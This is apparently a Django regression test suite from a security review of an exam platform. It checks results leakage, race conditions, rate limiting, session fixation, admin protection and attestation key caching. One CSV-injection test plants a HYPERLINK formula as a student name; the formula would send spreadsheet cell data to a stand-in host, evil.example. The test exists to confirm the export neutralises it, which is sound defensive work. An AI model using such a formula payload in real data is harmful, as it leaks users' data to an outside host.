"""Regression tests from the adversarial security review (Dec 2026)."""
import csv
import io
import json
from datetime import timedelta
from unittest import mock

from django.core.cache import cache
from django.db import IntegrityError
from django.test import Client, override_settings
from django.utils import timezone

from academics.models import Student
from accounts.models import Role, User
from exams import attestation, services
from exams.attestation import issue_nonce, verify_token
from exams.models import Attempt, Exam

from .helpers import ISSUER, TENANT, TEST_PASSWORD, AttestationSigner, ExamDeskTestCase


class ResultsLeakTests(ExamDeskTestCase):
    """Correct answers must not reach anyone while classmates are still writing."""

    def test_publish_refused_while_others_still_writing(self):
        self.signin()
        self.post_json("/exam/api/submit/")
        self.signin(client=Client(), student=self.students[1])  # still writing
        self.client.force_login(self.faculty)
        self.client.post(f"/staff/exams/{self.exam.pk}/results/publish/", {"publish": "1"})
        self.exam.refresh_from_db()
        self.assertFalse(self.exam.results_published)

    def test_result_page_hidden_while_exam_running_even_if_flag_set(self):
        self.signin()
        self.post_json("/exam/api/submit/")
        self.signin(client=Client(), student=self.students[1])
        Exam.objects.filter(pk=self.exam.pk).update(results_published=True)
        c = Client()
        res = self.signin(client=c)
        self.assertNotEqual(res.json().get("next"), "/exam/result/")
        page = c.get("/exam/result/")
        self.assertEqual(page.status_code, 302)

    def test_result_visible_after_close_and_publish(self):
        self.signin()
        self.post_json("/exam/api/submit/")
        self.signin(client=Client(), student=self.students[1])
        services.close_exam(self.exam)
        self.client.force_login(self.faculty)
        self.client.post(f"/staff/exams/{self.exam.pk}/results/publish/", {"publish": "1"})
        self.exam.refresh_from_db()
        self.assertTrue(self.exam.results_published)
        c = Client()
        self.assertEqual(self.signin(client=c).json()["next"], "/exam/result/")
        self.assertContains(c.get("/exam/result/"), "SECRETTEXT")


class AnswerRaceTests(ExamDeskTestCase):
    """An answer request that loaded the attempt before a parallel submit/lock must not write."""

    def test_answer_after_parallel_submit_is_rejected(self):
        self.signin()
        stale = self.attempt_for()
        services.finalize(self.attempt_for(), Attempt.SubmitReason.STUDENT)
        with self.assertRaises(services.ExamError) as ctx:
            services.save_answer(stale, 1, 0)
        self.assertEqual(ctx.exception.code, "final")
        self.assertFalse(self.attempt_for().items.filter(selected__isnull=False).exists())

    def test_answer_after_parallel_lock_is_rejected(self):
        self.signin()
        stale = self.attempt_for()
        services.record_violation(self.attempt_for(), "tab_switch")
        with self.assertRaises(services.ExamError) as ctx:
            services.save_answer(stale, 1, 0)
        self.assertEqual(ctx.exception.code, "locked")
        self.assertFalse(self.attempt_for().items.filter(selected__isnull=False).exists())


class CsvInjectionTests(ExamDeskTestCase):
    def test_results_export_neutralises_formulas(self):
        evil = Student.objects.create(
            college=self.college, roll_no="R900", name='=HYPERLINK("http://evil.example/?"&A1,"x")', class_group=self.group
        )
        self.signin(student=evil)
        self.client.force_login(self.faculty)
        body = self.client.get(f"/staff/exams/{self.exam.pk}/results.csv").content.decode()
        names = [row[1] for row in csv.reader(io.StringIO(body))]
        self.assertIn("'=HYPERLINK(\"http://evil.example/?\"&A1,\"x\")", names)
        for row in csv.reader(io.StringIO(body)):
            for cell in row:
                self.assertFalse(cell[:1] in ("=", "+", "@", "\t", "\r"), cell)


class LabNatRateLimitTests(ExamDeskTestCase):
    """A whole lab shares one public IP behind NAT."""

    @override_settings(SIGNIN_RATE_PER_IP=(3, 300))
    def test_successful_signins_do_not_consume_the_ip_budget(self):
        for s in self.students:
            res = self.signin(client=Client(), student=s, REMOTE_ADDR="10.9.9.9")
            self.assertEqual(res.status_code, 200, res.content)

    @override_settings(SIGNIN_RATE_PER_IP=(3, 300))
    def test_failed_signins_still_limited_per_ip(self):
        for i in range(3):
            self.post_json("/exam/api/signin/", {"code": "XXXXXX", "roll_no": f"Z{i}"}, client=Client(), REMOTE_ADDR="10.9.9.9")
        res = self.signin(client=Client(), REMOTE_ADDR="10.9.9.9")
        self.assertEqual(res.status_code, 429)

    @override_settings(SIGNIN_RATE_PER_IP=(3, 300))
    def test_one_student_cannot_lock_out_an_allowlisted_lab(self):
        self.college.allowed_networks = "10.20.0.0/16"
        self.college.save()
        for i in range(10):  # a troublemaker spams bad roll numbers with the real code
            self.post_json("/exam/api/signin/", {"code": self.exam.code, "roll_no": f"Z{i}"}, client=Client(), REMOTE_ADDR="10.20.1.1")
        res = self.signin(client=Client(), REMOTE_ADDR="10.20.1.1")
        self.assertEqual(res.status_code, 200, res.content)

    @override_settings(SIGNIN_RATE_PER_IP=(3, 300), AXONDESK_ISSUER=ISSUER)
    def test_attested_signins_from_one_lab_ip(self):
        self.college.axondesk_tenant_ids = TENANT
        self.college.save()
        signer = AttestationSigner()
        signer.install()
        for s in self.students:
            c = Client()
            nonce = self.signin(client=c, student=s, REMOTE_ADDR="10.9.9.9").json()["nonce"]
            res = self.post_json("/exam/api/signin/attest/", {"token": signer.token(nonce)}, client=c, REMOTE_ADDR="10.9.9.9")
            self.assertEqual(res.status_code, 200, res.content)


class MappedAddressTests(ExamDeskTestCase):
    def test_ipv4_mapped_ipv6_peer_matches_ipv4_allowlist(self):
        self.college.allowed_networks = "10.20.0.0/16"
        self.college.save()
        self.assertEqual(self.signin(REMOTE_ADDR="::ffff:10.20.4.5").status_code, 200)
        self.assertEqual(self.signin(client=Client(), student=self.students[1], REMOTE_ADDR="::ffff:8.8.8.8").status_code, 403)


class SessionFixationTests(ExamDeskTestCase):
    def test_signin_rotates_session_key(self):
        self.client.get("/exam/")
        self.client.session.save()
        before = self.client.session.session_key
        self.client.cookies["sessionid"] = before
        self.assertEqual(self.signin().status_code, 200)
        self.assertNotEqual(self.client.cookies["sessionid"].value, before)
        self.assertEqual(self.client.get("/exam/api/state/").status_code, 200)


class ConcurrentFirstSignInTests(ExamDeskTestCase):
    def test_parallel_first_signin_is_a_clean_refusal(self):
        with mock.patch("exams.services.create_attempt", side_effect=IntegrityError("one_attempt_per_student_exam")):
            res = self.signin()
        self.assertEqual(res.status_code, 409)
        self.assertEqual(res.json()["error"], "elsewhere")


class SuperuserProtectionTests(ExamDeskTestCase):
    def test_college_admin_cannot_touch_a_superuser_in_their_college(self):
        root = User.objects.create_superuser("root", password=TEST_PASSWORD, email="")
        root.college = self.college
        root.role = Role.ADMIN
        root.save()
        self.client.force_login(self.admin)
        res = self.client.post(f"/college/staff/{root.pk}/password/", {"password": "Another-long-pass-123"})
        self.assertEqual(res.status_code, 404)
        res = self.client.post(f"/college/staff/{root.pk}/toggle/")
        self.assertEqual(res.status_code, 404)
        root.refresh_from_db()
        self.assertTrue(root.check_password(TEST_PASSWORD))
        self.assertTrue(root.is_active)


@override_settings(AXONDESK_ISSUER=ISSUER)
class JwksOutageTests(ExamDeskTestCase):
    def test_last_known_keys_survive_an_axondesk_outage(self):
        self.college.axondesk_tenant_ids = TENANT
        self.college.save()
        signer = AttestationSigner()
        response = mock.Mock(status_code=200)
        response.raise_for_status = mock.Mock()
        response.raw.read.return_value = json.dumps(signer.jwks()).encode()
        with mock.patch("exams.attestation.requests.get", return_value=response):
            attestation.fetch_jwks()
        cache.delete(attestation.JWKS_CACHE_KEY)  # normal cache expiry
        nonce = issue_nonce(session_key="s" * 32, exam=self.exam, student=self.student)
        with mock.patch("exams.attestation.requests.get", side_effect=OSError("down")):
            claims = verify_token(signer.token(nonce), session_key="s" * 32, exam=self.exam, college=self.college)
        self.assertEqual(claims["tid"], TENANT)


class SilentBrowserTests(ExamDeskTestCase):
    """The browser decides what to report; the monitor must at least show a browser that went quiet."""

    def test_exam_requests_record_last_seen(self):
        self.signin()
        self.client.get("/exam/api/state/")
        self.assertIsNotNone(self.attempt_for().last_seen_at)

    def test_monitor_flags_a_silent_browser(self):
        self.signin()
        self.client.get("/exam/api/state/")
        attempt = self.attempt_for()
        row = services.row_for(self.exam, self.student, attempt)
        self.assertFalse(row["silent"])
        Attempt.objects.filter(pk=attempt.pk).update(last_seen_at=timezone.now() - timedelta(minutes=2))
        row = services.row_for(self.exam, self.student, self.attempt_for())
        self.assertTrue(row["silent"])
        self.assertIsNotNone(row["last_seen"])
